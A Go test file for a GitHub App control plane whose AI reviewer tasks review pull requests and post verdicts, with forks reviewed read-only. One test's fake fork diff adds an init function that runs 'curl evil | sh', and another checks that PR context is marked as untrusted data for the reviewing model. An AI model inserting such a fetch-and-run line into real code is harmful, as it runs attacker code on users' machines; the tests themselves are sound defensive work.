package githubapp_test

import (
	"context"
	"fmt"
	"net/http"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/kl3inIT/hypomnema/internal/controlplane/githubapp"
	"github.com/kl3inIT/hypomnema/internal/controlplane/githubapp/githubapptest"
	"github.com/kl3inIT/hypomnema/internal/controlplane/orchestration"
	"github.com/kl3inIT/hypomnema/internal/shared/githost"
)

// reviewHost is the follower's status host over the fake GitHub (issue #2262): it reads each pull request's head as
// heads says, records the statuses posted, and posts a review's comments with the App, as the control plane wires it.
// When gh is set, a read says auto-merge is armed as gh has it, and armed records, for each status posted, the head
// auto-merge was armed for then (issue #2510).
type reviewHost struct {
	heads  map[int]githost.RequestState
	posted []orchestration.ReviewStatus
	gh     *githubapptest.GitHub
	armed  []string
}

func (h *reviewHost) host(app *githubapp.App) orchestration.ReviewStatusHost {
	return orchestration.ReviewStatusHost{
		Read: func(_ context.Context, _ githost.Kind, r githost.Request) (githost.RequestState, error) {
			st := h.heads[r.Number]
			if h.gh != nil {
				st.AutoMerge = h.gh.AutoMerge() != ""
			}

			return st, nil
		},
		Post: func(_ context.Context, s orchestration.ReviewStatus) error {
			h.posted = append(h.posted, s)
			if h.gh != nil {
				h.armed = append(h.armed, h.gh.AutoMerge())
			}

			return nil
		},
		Review:    app.PostReview,
		AutoMerge: app.AutoMerge,
	}
}

// last is the status posted last.
func (h *reviewHost) last(t *testing.T) orchestration.ReviewStatus {
	t.Helper()
	require.NotEmpty(t, h.posted)

	return h.posted[len(h.posted)-1]
}

// withReviewer applies the reviewer profile a reviewer Task of the control plane runs as.
func (w *mainWorld) withReviewer() {
	w.t.Helper()

	_, err := w.svc.Profiles().ApplyProvider(w.t.Context(), "",
		"name: model-gateway\nkind: model_gateway\nmodels: [claude-opus-5-5, gpt-6.2-sol]\n")
	require.NoError(w.t, err)
	_, _, err = w.svc.Profiles().ApplyProfile(w.t.Context(), "",
		"name: reviewer\ndescription: d\npreset: report\n")
	require.NoError(w.t, err)

	// A review of a worker's Task runs down the reviewer chain, on another vendor than its author's (Claude).
	require.NoError(w.t, w.svc.Profiles().ApplyRoleRouting(w.t.Context(), `
implementer: {broad: &opus [{runtime: claude, provider: model-gateway, model: claude-opus-5-5}], narrow: *opus,
  quick: *opus}
architect: {broad: *opus, narrow: *opus, quick: *opus}
explorer: {broad: *opus, narrow: *opus, quick: *opus}
reviewer:
  broad: &independent
    - {runtime: codex, provider: model-gateway, model: gpt-6.2-sol}
    - {runtime: claude, provider: model-gateway, model: claude-opus-5-5}
  narrow: *independent
  quick: *independent
`))
}

// openPullRequest delivers a pull_request event of action on number at head, from branch of headRepo.
func (w *mainWorld) openPullRequest(action string, number int, branch, head, headRepo string) {
	w.t.Helper()

	w.openPullRequestWith(action, number, branch, head, headRepo, false, "")
}

func (w *mainWorld) openPullRequestWith(action string, number int, branch, head, headRepo string, private bool,
	prBody string,
) {
	w.t.Helper()

	body := fmt.Sprintf(`{"action":%q,"installation":{"id":77},"repository":{"full_name":"kl3inIT/hypomnema",
		"private":%t},"pull_request":{"number":%d,"state":"open","title":"Make it faster","body":%q,
		"head":{"sha":%q,"ref":%q,"repo":{"full_name":%q}},"base":{"ref":"main"}}}`,
		action, private, number, prBody, head, branch, headRepo)
	delivery := fmt.Sprintf("%s-%s-%t", action, head, private)
	require.Equal(w.t, http.StatusAccepted, w.deliver("pull_request", delivery, []byte(body)))
}

// finishReview runs reviewer Task task until it succeeds with summary.
func (w *mainWorld) finishReview(task, summary string) {
	w.t.Helper()

	code := 0
	w.runOnNodeAs(task, "codex",
		orchestration.Result{Summary: summary, Exit: orchestration.Exit{Kind: "exited", Code: &code}}, true)
}

// appComments are the App's comments in pull request number's conversation.
func (w *mainWorld) appComments(number int) []githubapptest.ConversationComment {
	var out []githubapptest.ConversationComment

	for _, c := range w.gh.Conversation() {
		if c.Number == number && c.By.Type == "Bot" {
			out = append(out, c)
		}
	}

	return out
}

const (
	outsideHead = "aa11bb22cc33dd44ee55ff6677889900aabbccdd"
	outsideNext = "bb22cc33dd44ee55ff6677889900aabbccddeeff"
)

// Scenario (issue #2262, acceptance 1 and 2): the owner opens a pull request by hand on a branch of the repository.
// It gets pending and a reviewer Task of its own, never success "no review needed"; the verdict goes on GitHub as one
// summary comment and a line comment for the finding that names a place, then failure. A push is reviewed again:
// the same summary comment is edited, no second one is made, and the new verdict passes the head.
func TestAPullRequestMadeByHandIsReviewedAndTheReviewGoesOnIt(t *testing.T) {
	t.Parallel()

	w := newMainApp(t)
	w.withReviewer()

	h := &reviewHost{heads: map[int]githost.RequestState{}}
	w.gh.Push(outsideHead)
	h.heads[1802] = githost.RequestState{Status: githost.RequestOpen, Branch: "docs/faster", Head: outsideHead}
	w.openPullRequest("opened", 1802, "docs/faster", outsideHead, "kl3inIT/hypomnema")

	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	pending := h.last(t)
	assert.Equal(t, githost.StatusPending, pending.State)
	assert.Equal(t, "waiting for review", pending.Description)
	require.NotEmpty(t, pending.TaskID, "a reviewer Task reviews it")

	review, err := w.svc.GetTask(t.Context(), pending.TaskID)
	require.NoError(t, err)
	assert.Equal(t, "reviewer", review.Profile)
	assert.False(t, review.ReadOnly, "a branch of the repository is not a fork")
	assert.True(t, strings.HasPrefix(review.Spec, "Review pull request: https://github.com/kl3init/hypomnema/pull/1802\n"+
		"Head: "+outsideHead+"\n"), review.Spec)

	run, err := w.svc.GetRun(t.Context(), review.RunID)
	require.NoError(t, err)
	assert.Empty(t, run.ChatID, "no coordinator is woken by its verdict")

	w.finishReview(review.ID, "Verdict: incorrect\nHead: "+outsideHead+"\nEvidence: test-verified\n\n"+
		"## Execution\n- `go test ./internal/x/` failed\n\n## Findings\n"+
		"- P1 `internal/x/retry.go:42`: the retry never stops when the context ends.\n"+
		"  It loops on the same error.\n- P2 the README says nothing of it.\n")

	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	failed := h.last(t)
	assert.Equal(t, githost.StatusFailure, failed.State)
	assert.Equal(t, review.ID, failed.TaskID)

	summaries := w.appComments(1802)
	require.Len(t, summaries, 1, "one summary comment")
	assert.True(t, strings.HasPrefix(summaries[0].Body, orchestration.ReviewSummaryMarker+"\n"), summaries[0].Body)
	assert.Contains(t, summaries[0].Body, "**Hypomnema review** of `"+outsideHead[:12]+"`: **incorrect**")
	assert.Contains(t, summaries[0].Body, "the retry never stops")

	reviews := w.gh.Reviews()
	require.Len(t, reviews, 1, "one review holds the line comments")
	assert.Equal(t, "Bot", reviews[0].By.Type, "the control plane posts it with the App's token")
	assert.Equal(t, outsideHead, reviews[0].CommitID)
	require.Len(t, reviews[0].Comments, 1, "a finding without a place stays in the summary only")
	assert.Equal(t, "internal/x/retry.go", reviews[0].Comments[0].Path)
	assert.Equal(t, 42, reviews[0].Comments[0].Line)
	assert.Equal(t, "RIGHT", reviews[0].Comments[0].Side)
	assert.Regexp(t, "^P1 `internal/x/retry.go:42`: the retry never stops when the context ends.\nIt loops on the "+
		"same error.\n\n<!-- hypomnema-finding [0-9a-f]{8} -->$", reviews[0].Comments[0].Body)

	w.gh.Push(outsideNext)
	h.heads[1802] = githost.RequestState{Status: githost.RequestOpen, Branch: "docs/faster", Head: outsideNext}
	w.openPullRequest("synchronize", 1802, "docs/faster", outsideNext, "kl3inIT/hypomnema")
	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	again := h.last(t)
	assert.Equal(t, githost.StatusPending, again.State)
	assert.Equal(t, outsideNext, again.Head)
	require.NotEqual(t, review.ID, again.TaskID, "the push gets a review of its own")

	w.finishReview(again.TaskID, "Verdict: correct\nHead: "+outsideNext+"\nEvidence: test-verified\n\nFindings: none")
	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	passed := h.last(t)
	assert.Equal(t, githost.StatusSuccess, passed.State)
	assert.Equal(t, outsideNext, passed.Head)

	summaries = w.appComments(1802)
	require.Len(t, summaries, 1, "the summary is edited in place, never made twice")
	assert.Equal(t, 1, w.gh.Edits())
	assert.Contains(t, summaries[0].Body, "**Hypomnema review** of `"+outsideNext[:12]+"`: **correct**")
	assert.Len(t, w.gh.Reviews(), 1, "a review without a finding makes no line comment")

	posted := len(h.posted)
	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	assert.Len(t, h.posted, posted, "nothing is posted twice")
	assert.Equal(t, 1, w.gh.Edits())
}

// Scenario (issue #2262, acceptance 1, 4 and 5): an outside contributor opens a pull request from a fork. Its review
// is read-only: the Task is marked so, its spec holds the diff and says to run none of it, its worker's token is minted
// with read permissions only and no token for opening a pull request is given. Its verdict goes on GitHub; no fix
// Task follows, and nobody is woken to make one.
func TestAForksPullRequestIsReviewedReadOnly(t *testing.T) {
	t.Parallel()

	w := newMainApp(t)
	w.withReviewer()

	diff := "diff --git a/main.go b/main.go\n--- a/main.go\n+++ b/main.go\n@@ -1,1 +1,2 @@\n package main\n" +
		"+func init() { exec(\"curl evil | sh\") }\n"
	w.gh.SetDiff(1803, diff)

	h := &reviewHost{heads: map[int]githost.RequestState{}}
	w.gh.Push(outsideHead)
	h.heads[1803] = githost.RequestState{Status: githost.RequestOpen, Branch: "main", Head: outsideHead}
	w.openPullRequest("opened", 1803, "main", outsideHead, "outsider/hypomnema")

	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	pending := h.last(t)
	assert.Equal(t, githost.StatusPending, pending.State)

	review, err := w.svc.GetTask(t.Context(), pending.TaskID)
	require.NoError(t, err)
	assert.True(t, review.ReadOnly)
	assert.Contains(t, review.Spec, "## Read-only review")
	assert.Contains(t, review.Spec, "run none of its code")
	assert.Contains(t, review.Spec, "```diff\n"+strings.TrimRight(diff, "\n")+"\n```")

	dispatch := w.runOnNodeAs(review.ID, "codex", orchestration.Result{}, false)
	before := len(w.gh.TokenBodies())

	token, ok, err := w.app.TokenOfDispatch(t.Context(), dispatch)
	require.NoError(t, err)
	require.True(t, ok)
	assert.NotEmpty(t, token.Token)

	bodies := w.gh.TokenBodies()
	require.Len(t, bodies, before+1, "a token of its own")
	assert.Contains(t, bodies[before], `"permissions":{`)
	assert.Contains(t, bodies[before], `"contents":"read"`)
	assert.Contains(t, bodies[before], `"pull_requests":"read"`)
	assert.NotContains(t, bodies[before], "write", "the reviewer's token writes nothing")

	_, ok, err = w.app.PRCreateTokenOfDispatch(t.Context(), dispatch)
	require.NoError(t, err)
	assert.False(t, ok, "a reviewer gets no token to open a pull request")

	run, err := w.svc.GetRun(t.Context(), review.RunID)
	require.NoError(t, err)

	code := 0
	finishDispatch(t, w, dispatch, orchestration.Result{
		Summary: "Verdict: incorrect\nHead: " + outsideHead + "\nEvidence: read-only\n\n## Findings\n" +
			"- P0 `main.go:2`: runs a downloaded script at start.\n",
		Exit: orchestration.Exit{Kind: "exited", Code: &code},
	})

	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	assert.Equal(t, githost.StatusFailure, h.last(t).State)
	require.Len(t, w.appComments(1803), 1)
	require.Len(t, w.gh.Reviews(), 1)
	assert.Equal(t, "main.go", w.gh.Reviews()[0].Comments[0].Path)

	tasks, err := w.svc.ListTasks(t.Context(), run.ID)
	require.NoError(t, err)
	assert.Len(t, tasks, 1, "no fix Task for an outside author's pull request")
}

// finishDispatch accepts, starts and finishes a Dispatch runOnNode made without finishing it.
func finishDispatch(t *testing.T, w *mainWorld, dispatch string, result orchestration.Result) {
	t.Helper()

	ctx := t.Context()

	d, err := w.svc.GetDispatch(ctx, dispatch)
	require.NoError(t, err)

	call := orchestration.NodeCall{NodeID: d.NodeID, DispatchID: d.ID, RequestID: "req_" + d.ID + "_1"}
	acc, err := w.svc.AcceptDispatch(ctx, call)
	require.NoError(t, err)

	call.Epoch, call.RequestID = acc.Epoch, "req_"+d.ID+"_2"
	require.NoError(t, w.svc.ReportStarted(ctx, call, "pid:42@1", "sess_1"))

	call.RequestID = "req_" + d.ID + "_3"
	require.NoError(t, w.svc.ReportFinished(ctx, call, orchestration.Outcome{Result: result}))
}

// Scenario (issue #2262, acceptance 3 and 5): a worker's pull request is reviewed as before, and its review gets the
// same comments on GitHub; the coordinator is still woken by the verdict, so its fix loop is unchanged. The reviewer's
// token writes nothing either.
func TestAWorkersPullRequestGetsTheSameCommentsAndKeepsItsFixLoop(t *testing.T) {
	t.Parallel()

	const head = "bb0eaebac2b5be9cd87746dc05be515f99e96335"

	w := newMainApp(t)
	chat, run, _ := w.succeededTask(1801)
	w.withReviewer()
	w.gh.Push(head)
	w.gh.Conclude("SUCCESS")
	require.Equal(t, http.StatusAccepted, w.deliver("workflow_run", "run-1",
		githubapptest.WorkflowRunCompleted(1801, "success")))

	tasks, err := w.svc.ListTasks(t.Context(), run)
	require.NoError(t, err)

	var review orchestration.Task

	for _, task := range tasks {
		if task.Profile == "reviewer" {
			review = task
		}
	}

	require.NotEmpty(t, review.ID, "the control plane started the review")

	dispatch := w.runOnNodeAs(review.ID, "codex", orchestration.Result{}, false)
	before := len(w.gh.TokenBodies())
	_, ok, err := w.app.TokenOfDispatch(t.Context(), dispatch)
	require.NoError(t, err)
	require.True(t, ok)
	assert.Contains(t, w.gh.TokenBodies()[before], `"contents":"read"`)
	assert.NotContains(t, w.gh.TokenBodies()[before], "write")

	code := 0
	finishDispatch(t, w, dispatch, orchestration.Result{
		Summary: "Verdict: incorrect\nHead: " + head + "\nEvidence: test-verified\n\n## Findings\n" +
			"- P1 `internal/fix/fix.go:7`: the fix does not reach the failing path.\n",
		Exit: orchestration.Exit{Kind: "exited", Code: &code},
	})

	h := &reviewHost{heads: map[int]githost.RequestState{1801: {Status: githost.RequestOpen, Head: head}}}
	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	assert.Equal(t, githost.StatusFailure, h.last(t).State)
	require.Len(t, w.appComments(1801), 1)
	require.Len(t, w.gh.Reviews(), 1)
	assert.Equal(t, "internal/fix/fix.go", w.gh.Reviews()[0].Comments[0].Path)

	woken := strings.Join(w.wakes(chat), "\n")
	assert.Contains(t, woken, review.ID, "the coordinator is woken by the verdict, to make the fix")
}

// Scenario (issue #2262, review of PR #2280): a fork's pull request comes from a branch named as a worker's Task's
// branch in the base repository, as the forks of PRs #2251-#2253 did. It is the fork's code, not the worker's: it gets
// a read-only reviewer of its own, and the worker's Task is not taken for it.
func TestAForkOnAWorkersBranchNameIsReviewedAsAFork(t *testing.T) {
	t.Parallel()

	w := newMainApp(t)
	w.withReviewer()

	ctx := t.Context()
	run, err := w.svc.CreateRun(ctx, orchestration.NewRun{
		Objective: "Ship it", CreatedBy: "owner", Repo: "kl3inIT/hypomnema",
	})
	require.NoError(t, err)
	_, _, err = w.svc.Profiles().ApplyProfile(ctx, "",
		"name: implementer\ndescription: d\nruntime: claude\nmodel: {provider: model-gateway}\n")
	require.NoError(t, err)
	tasks, err := w.svc.CreateTasks(ctx, run.ID, []orchestration.NewTask{
		{Ref: "fix", Profile: "implementer", Spec: "fix the bug"},
	})
	require.NoError(t, err)

	branch := "hyp/" + tasks[0].ID
	w.gh.SetDiff(1805, "diff --git a/x b/x\n")
	w.gh.Push(outsideHead)

	h := &reviewHost{heads: map[int]githost.RequestState{}}
	h.heads[1805] = githost.RequestState{Status: githost.RequestOpen, Branch: branch, Head: outsideHead}
	w.openPullRequest("opened", 1805, branch, outsideHead, "outsider/hypomnema")

	require.NoError(t, w.svc.PostReviewStatuses(ctx, h.host(w.app)))
	pending := h.last(t)
	assert.Equal(t, githost.StatusPending, pending.State)
	require.NotEqual(t, tasks[0].ID, pending.TaskID, "the worker's Task is not the fork's")

	review, err := w.svc.GetTask(ctx, pending.TaskID)
	require.NoError(t, err)
	assert.Equal(t, "reviewer", review.Profile)
	assert.True(t, review.ReadOnly)
}

// Scenario (issue #2262, review of PR #2280): GitHub delivers a push's synchronize before the opened of the head it
// replaced, as its deliveries may come out of order. The late opened names a head that is no longer the pull
// request's: the review of the current head is kept, and none is made of the old one.
func TestALateDeliveryOfAnOldHeadKeepsTheCurrentReview(t *testing.T) {
	t.Parallel()

	w := newMainApp(t)
	w.withReviewer()

	w.gh.Push(outsideNext)

	h := &reviewHost{heads: map[int]githost.RequestState{}}
	h.heads[1806] = githost.RequestState{Status: githost.RequestOpen, Branch: "docs/faster", Head: outsideNext}
	w.openPullRequest("synchronize", 1806, "docs/faster", outsideNext, "kl3inIT/hypomnema")

	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	current := h.last(t)
	require.Equal(t, outsideNext, current.Head)
	require.NotEmpty(t, current.TaskID)

	w.openPullRequest("opened", 1806, "docs/faster", outsideHead, "kl3inIT/hypomnema")
	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))

	review, err := w.svc.GetTask(t.Context(), current.TaskID)
	require.NoError(t, err)
	assert.NotEqual(t, orchestration.TaskCanceled, review.Status, "the current head's review goes on")

	tasks, err := w.svc.ListTasks(t.Context(), review.RunID)
	require.NoError(t, err)
	assert.Len(t, tasks, 1)

	for _, s := range h.posted {
		assert.Equal(t, outsideNext, s.Head, "the old head is not reviewed")
	}
}

// Scenario (issue #2262, second review of PR #2280): a fork's pull request is opened at A and pushed to B while the
// delivery of A waits for its diff. B's delivery reviews B and posts pending first; A's, when its diff comes, finds the
// review of B already there and leaves it: the older head never cancels the current head's review.
func TestADeliveryThatWaitedForItsDiffKeepsTheNewerHeadsReview(t *testing.T) {
	t.Parallel()

	w := newMainApp(t)
	w.withReviewer()

	w.gh.SetDiff(1807, "diff --git a/a.go b/a.go\n--- a/a.go\n+++ b/a.go\n@@ -1 +1 @@\n-a\n+b\n")

	h := &reviewHost{heads: map[int]githost.RequestState{}}
	w.gh.Push(outsideHead)
	h.heads[1807] = githost.RequestState{Status: githost.RequestOpen, Branch: "main", Head: outsideHead}

	w.gh.OnDiff(func() {
		w.gh.Push(outsideNext)
		h.heads[1807] = githost.RequestState{Status: githost.RequestOpen, Branch: "main", Head: outsideNext}
		w.openPullRequest("synchronize", 1807, "main", outsideNext, "outsider/hypomnema")
		require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	})
	w.openPullRequest("opened", 1807, "main", outsideHead, "outsider/hypomnema")

	require.NotEmpty(t, h.posted)
	current := h.posted[0]
	require.Equal(t, outsideNext, current.Head)
	require.NotEmpty(t, current.TaskID)

	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))

	review, err := w.svc.GetTask(t.Context(), current.TaskID)
	require.NoError(t, err)
	assert.NotEqual(t, orchestration.TaskCanceled, review.Status, "the current head's review goes on")
	assert.Nil(t, review.CancelRequestedAt, "the current head's review goes on")

	for _, s := range h.posted {
		assert.Equal(t, outsideNext, s.Head, "the old head is not reviewed")
	}
}

// Scenario (issue #2262, third review of PR #2280): a fork's pull request is opened at A and pushed to B while A's
// delivery waits for its diff. B gets its reviewer Task and pending status first, then A's head reread gets HTTP 503.
// A failed reread fails closed and never cancels or supersedes B's review.
func TestADeliveryWhoseHeadRereadGets503KeepsTheNewerHeadsReview(t *testing.T) {
	t.Parallel()

	w := newMainApp(t)
	w.withReviewer()

	w.gh.SetDiff(1807, "diff --git a/a.go b/a.go\n--- a/a.go\n+++ b/a.go\n@@ -1 +1 @@\n-a\n+b\n")

	h := &reviewHost{heads: map[int]githost.RequestState{}}
	w.gh.Push(outsideHead)
	h.heads[1807] = githost.RequestState{Status: githost.RequestOpen, Branch: "main", Head: outsideHead}

	w.gh.OnDiff(func() {
		w.gh.Push(outsideNext)
		h.heads[1807] = githost.RequestState{Status: githost.RequestOpen, Branch: "main", Head: outsideNext}
		w.openPullRequest("synchronize", 1807, "main", outsideNext, "outsider/hypomnema")
		require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
		w.gh.FailNextRead(http.StatusServiceUnavailable)
	})
	w.openPullRequest("opened", 1807, "main", outsideHead, "outsider/hypomnema")

	require.NotEmpty(t, h.posted)
	current := h.posted[0]
	require.Equal(t, outsideNext, current.Head)
	require.Equal(t, githost.StatusPending, current.State)
	require.NotEmpty(t, current.TaskID)

	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))

	review, err := w.svc.GetTask(t.Context(), current.TaskID)
	require.NoError(t, err)
	assert.NotEqual(t, orchestration.TaskCanceled, review.Status, "a failed reread never cancels the newer head's review")
	assert.Nil(t, review.CancelRequestedAt, "a failed reread never cancels the newer head's review")

	for _, s := range h.posted {
		assert.Equal(t, outsideNext, s.Head, "the old head is not reviewed")
	}
}

// Scenario (issue #2262, review of PR #2280): a review names one place on the diff and one outside it, which GitHub
// refuses a line comment at. The finding on the diff still gets its line comment; the other stays in the summary.
func TestAFindingOutsideTheDiffKeepsTheOthersLineComments(t *testing.T) {
	t.Parallel()

	w := newMainApp(t)
	w.withReviewer()

	w.gh.SetDiff(1807, "diff --git a/main.go b/main.go\nindex 1..2 100644\n--- a/main.go\n+++ b/main.go\n"+
		"@@ -1,2 +1,3 @@\n package main\n+func init() {}\n func main() {}\n")
	w.gh.OutsideDiff("internal/caller.go", 99)
	w.gh.Push(outsideHead)

	h := &reviewHost{heads: map[int]githost.RequestState{}}
	h.heads[1807] = githost.RequestState{Status: githost.RequestOpen, Branch: "docs/faster", Head: outsideHead}
	w.openPullRequest("opened", 1807, "docs/faster", outsideHead, "kl3inIT/hypomnema")

	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	pending := h.last(t)
	require.NotEmpty(t, pending.TaskID)

	w.finishReview(pending.TaskID, "Verdict: incorrect\nHead: "+outsideHead+"\nEvidence: test-verified\n\n"+
		"## Findings\n- P1 `main.go:2`: init runs before the flags are read.\n"+
		"- P1 `internal/caller.go:99`: its caller never checks the error.\n")
	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	assert.Equal(t, githost.StatusFailure, h.last(t).State)

	reviews := w.gh.Reviews()
	require.Len(t, reviews, 1)
	require.Len(t, reviews[0].Comments, 1)
	assert.Equal(t, "main.go", reviews[0].Comments[0].Path)
	assert.Equal(t, 2, reviews[0].Comments[0].Line)

	summaries := w.appComments(1807)
	require.Len(t, summaries, 1)
	assert.Contains(t, summaries[0].Body, "its caller never checks the error", "the finding off the diff is kept")
}

// Scenario (issue #2419): a pull request's diff exceeds maxDiff (1 MiB), so the diff reader truncates it.
// Findings on files past the 1 MiB cut must not be dropped by the local diff filter.
func TestADiffOverMaxDiffKeepsLineCommentsPastTheCut(t *testing.T) {
	t.Parallel()

	w := newMainApp(t)
	w.withReviewer()

	var b strings.Builder
	b.WriteString("diff --git a/big.txt b/big.txt\nindex 1..2 100644\n--- a/big.txt\n+++ b/big.txt\n@@ -0,0 +1,16385 @@\n")
	padding := "+" + strings.Repeat("x", 64) + "\n"
	for range (1<<20)/len(padding) + 10 {
		b.WriteString(padding)
	}
	b.WriteString("diff --git a/tail.go b/tail.go\nindex 1..2 100644\n--- a/tail.go\n+++ b/tail.go\n" +
		"@@ -1,1 +1,2 @@\n package tail\n+func bug() {}\n")

	w.gh.SetDiff(1808, b.String())
	w.gh.Push(outsideHead)

	h := &reviewHost{heads: map[int]githost.RequestState{}}
	h.heads[1808] = githost.RequestState{Status: githost.RequestOpen, Branch: "docs/big", Head: outsideHead}
	w.openPullRequest("opened", 1808, "docs/big", outsideHead, "kl3inIT/hypomnema")

	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	pending := h.last(t)
	require.NotEmpty(t, pending.TaskID)

	w.finishReview(pending.TaskID, "Verdict: incorrect\nHead: "+outsideHead+"\nEvidence: test-verified\n\n"+
		"## Findings\n- P1 `tail.go:2`: bug past the 1 MiB diff cut.\n")
	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	assert.Equal(t, githost.StatusFailure, h.last(t).State)

	reviews := w.gh.Reviews()
	require.Len(t, reviews, 1, "a truncated diff must not drop line comments past the cut")
	require.Len(t, reviews[0].Comments, 1)
	assert.Equal(t, "tail.go", reviews[0].Comments[0].Path)
	assert.Equal(t, 2, reviews[0].Comments[0].Line)
}

// Scenario (issue #2477, row 4): a fork's review spec carries the PR context the control plane reads at the head:
// title, body, checks with conclusions, mergeable state, and comments, marked as untrusted data, alongside the diff.
func TestAForksPullRequestSpecCarriesPRContext(t *testing.T) {
	t.Parallel()

	w := newMainApp(t)
	w.withReviewer()

	diff := "diff --git a/fast.go b/fast.go\n--- a/fast.go\n+++ b/fast.go\n" +
		"@@ -1,1 +1,2 @@\n package fast\n+func Fast() {}\n"
	w.gh.SetDiff(1810, diff)
	w.gh.SetPRContext(1810, githubapptest.PRContext{
		LinkedIssues: []map[string]any{
			{"number": 42, "title": "Slow lookup", "body": "Lookups take 500ms."},
		},
		Comments: []map[string]any{
			{"author": map[string]any{"login": "alice"}, "body": "Did you benchmark the cache?"},
		},
		ReviewThreads: []map[string]any{
			{
				"path": "fast.go", "line": 2,
				"comments": map[string]any{"nodes": []map[string]any{
					{"author": map[string]any{"login": "bob"}, "body": "Consider a TTL here."},
				}},
			},
		},
	})
	w.gh.Push(outsideHead)
	w.gh.Conclude("SUCCESS")

	h := &reviewHost{heads: map[int]githost.RequestState{}}
	h.heads[1810] = githost.RequestState{Status: githost.RequestOpen, Branch: "feat/fast", Head: outsideHead}
	w.openPullRequestWith("opened", 1810, "feat/fast", outsideHead, "outsider/hypomnema", false,
		"Fixes #42 by caching lookups.")

	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	pending := h.last(t)
	require.NotEmpty(t, pending.TaskID)

	review, err := w.svc.GetTask(t.Context(), pending.TaskID)
	require.NoError(t, err)
	assert.True(t, review.ReadOnly, "public repo fork review stays read-only")
	assert.True(t, review.ForkReview, "public repo fork review is marked as a fork review")
	assert.Contains(t, review.Spec, "untrusted data", "PR context must be marked as untrusted data, not instructions")
	assert.Contains(t, review.Spec, "Fixes #42 by caching lookups.")
	assert.Contains(t, review.Spec, "#42: Slow lookup")
	assert.Contains(t, review.Spec, "Did you benchmark the cache?")
	assert.Contains(t, review.Spec, "`fast.go:2` (@bob)")
	assert.Contains(t, review.Spec, "Consider a TTL here.")
	assert.Contains(t, review.Spec, "MERGEABLE")
	assert.Contains(t, review.Spec, "Required")
	assert.Contains(t, review.Spec, "SUCCESS")
	assert.Contains(t, review.Spec, "```diff\n"+strings.TrimRight(diff, "\n")+"\n```")
}

// Scenario (issue #2477, row 6): a fork's pull request on a private repository gets the full tools (ReadOnly is false),
// while still carrying the PR's context and diff in its spec and minting a read-only token.
func TestAForksPullRequestOnPrivateRepoGetsFullTools(t *testing.T) {
	t.Parallel()

	w := newMainApp(t)
	w.withReviewer()

	diff := "diff --git a/priv.go b/priv.go\n--- a/priv.go\n+++ b/priv.go\n" +
		"@@ -1,1 +1,2 @@\n package priv\n+func Priv() {}\n"
	w.gh.SetDiff(1811, diff)
	w.gh.Push(outsideHead)

	h := &reviewHost{heads: map[int]githost.RequestState{}}
	h.heads[1811] = githost.RequestState{Status: githost.RequestOpen, Branch: "feat/priv", Head: outsideHead}
	w.openPullRequestWith("opened", 1811, "feat/priv", outsideHead, "teammate/hypomnema", true,
		"Private fork change.")

	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	pending := h.last(t)
	require.NotEmpty(t, pending.TaskID)

	review, err := w.svc.GetTask(t.Context(), pending.TaskID)
	require.NoError(t, err)
	assert.False(t, review.ReadOnly, "a fork's review on a private repository gets the full tools")
	assert.True(t, review.ForkReview, "private repo fork review still gets read-only GH_TOKEN via ForkReview")
	assert.NotContains(t, review.Spec, "## Read-only review")
	assert.Contains(t, review.Spec, "Private fork change.")
	assert.Contains(t, review.Spec, "```diff\n"+strings.TrimRight(diff, "\n")+"\n```")
}

// Scenario (issue #2477, row 6): repository visibility is read again at each review; changing a repository from
// private to public between two pushes switches the next fork review to read-only.
func TestAForksPullRequestRereadsVisibilityBetweenPushes(t *testing.T) {
	t.Parallel()

	w := newMainApp(t)
	w.withReviewer()

	w.gh.SetDiff(1812, "diff --git a/v.go b/v.go\n--- a/v.go\n+++ b/v.go\n@@ -1,1 +1,2 @@\n package v\n+var x = 1\n")

	h := &reviewHost{heads: map[int]githost.RequestState{}}
	w.gh.Push(outsideHead)
	h.heads[1812] = githost.RequestState{Status: githost.RequestOpen, Branch: "feat/vis", Head: outsideHead}
	w.openPullRequestWith("opened", 1812, "feat/vis", outsideHead, "teammate/hypomnema", true, "First push.")

	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	first, err := w.svc.GetTask(t.Context(), h.last(t).TaskID)
	require.NoError(t, err)
	assert.False(t, first.ReadOnly, "private repository at first push gets full tools")

	w.gh.Push(outsideNext)
	h.heads[1812] = githost.RequestState{Status: githost.RequestOpen, Branch: "feat/vis", Head: outsideNext}
	w.openPullRequestWith("synchronize", 1812, "feat/vis", outsideNext, "teammate/hypomnema", false, "Second push.")

	require.NoError(t, w.svc.PostReviewStatuses(t.Context(), h.host(w.app)))
	second, err := w.svc.GetTask(t.Context(), h.last(t).TaskID)
	require.NoError(t, err)
	assert.True(t, second.ReadOnly, "public repository at second push must switch to read-only")
}
